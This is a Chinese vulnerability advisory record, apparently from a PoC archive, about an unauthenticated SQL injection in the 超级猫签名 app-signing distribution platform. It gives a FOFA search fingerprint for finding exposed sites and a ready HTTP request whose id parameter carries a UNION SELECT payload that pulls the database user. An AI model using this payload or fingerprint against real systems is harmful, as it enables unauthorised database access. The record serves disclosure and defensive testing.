---
title: 超级猫签名APP分发平台前台存在SQL注入漏洞
cve: ''
severity: 高危
type: SQL注入
vendor: ''
product: 超级猫签名APP分发平台
published: '2024-07-28'
poc: Public
language: http
source: https://www.ddpoc.com/DVB-2024-7680.html
biupoc_url: https://poc.biu.life/ti/n9kmaLbLcJl9IYO77JyS0EHa01jIlcf-kV_mJqiv17d7l6JHb9C9JRbEtdKK8U5Lk_R9ZLL826b4JaZzEQfRWBRhuiIdZDlWmiS3yY-IvG9y_9Ey
references:
- https://www.ddpoc.com/DVB-2024-7680.html
---

# 超级猫签名APP分发平台前台存在SQL注入漏洞

> 数据来源：[BiuPoC](https://poc.biu.life/ti/n9kmaLbLcJl9IYO77JyS0EHa01jIlcf-kV_mJqiv17d7l6JHb9C9JRbEtdKK8U5Lk_R9ZLL826b4JaZzEQfRWBRhuiIdZDlWmiS3yY-IvG9y_9Ey) ｜ 归档时间：2026-12-09
> 仅用于安全研究与授权测试，请勿用于未授权访问。

## 概要

- **危害等级**：高危
- **漏洞类型**：SQL注入
- **影响产品**：超级猫签名APP分发平台
- **收录日期**：2024-07-28
- **PoC 状态**：Public

## 描述

超级猫超级签名分发平台是一个安卓苹果APP分发平台，能够对所有安卓苹果的APP进行签名分发，使所有自行开发的APP能够签名使用，包括登录注册等功能，还提供有SDK

## PoC

```http
# 超级猫签名APP分发平台前台存在SQL注入漏洞



超级猫超级签名分发平台是一个安卓苹果APP分发平台，能够对所有安卓苹果的APP进行签名分发，使所有自行开发的APP能够签名使用，包括登录注册等功能，还提供有SDK



## fofa



```java

"/themes/97013266/public/static/css/pc.css"

```



## poc



```yaml

GET /user/install/downfile_ios?id=') UNION ALL SELECT NULL,NULL,CONCAT(IFNULL(CAST(CURRENT_USER() AS NCHAR),0x20)),NULL,NULL,NULL,NULL,NULL,NULL,NULL,NULL,NULL,NULL,NULL,NULL,NULL,NULL,NULL,NULL,NULL,NULL,NULL,NULL,NULL,NULL,NULL-- - HTTP/1.1

Cache-Control: no-cache

User-Agent: Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/126.0.0.0 Safari/537.36

Host: 127.0.0.1:81

Accept: */*

Accept-Encoding: gzip, deflate

Connection: close

```



![image-20240727115946636](https://sydgz2-1310358933.cos.ap-guangzhou.myqcloud.com/pic/202407271159715.png)



## 漏洞来源



- https://mp.weixin.qq.com/s/xTcnm_fFubFCYw4LhIXwkQ
```

独立文件：[`pocs/2024/2024_超级猫签名app分发平台前台存在sql注入漏洞.http`](../../pocs/2024/2024_超级猫签名app分发平台前台存在sql注入漏洞.http)


## 参考链接

- https://www.ddpoc.com/DVB-2024-7680.html
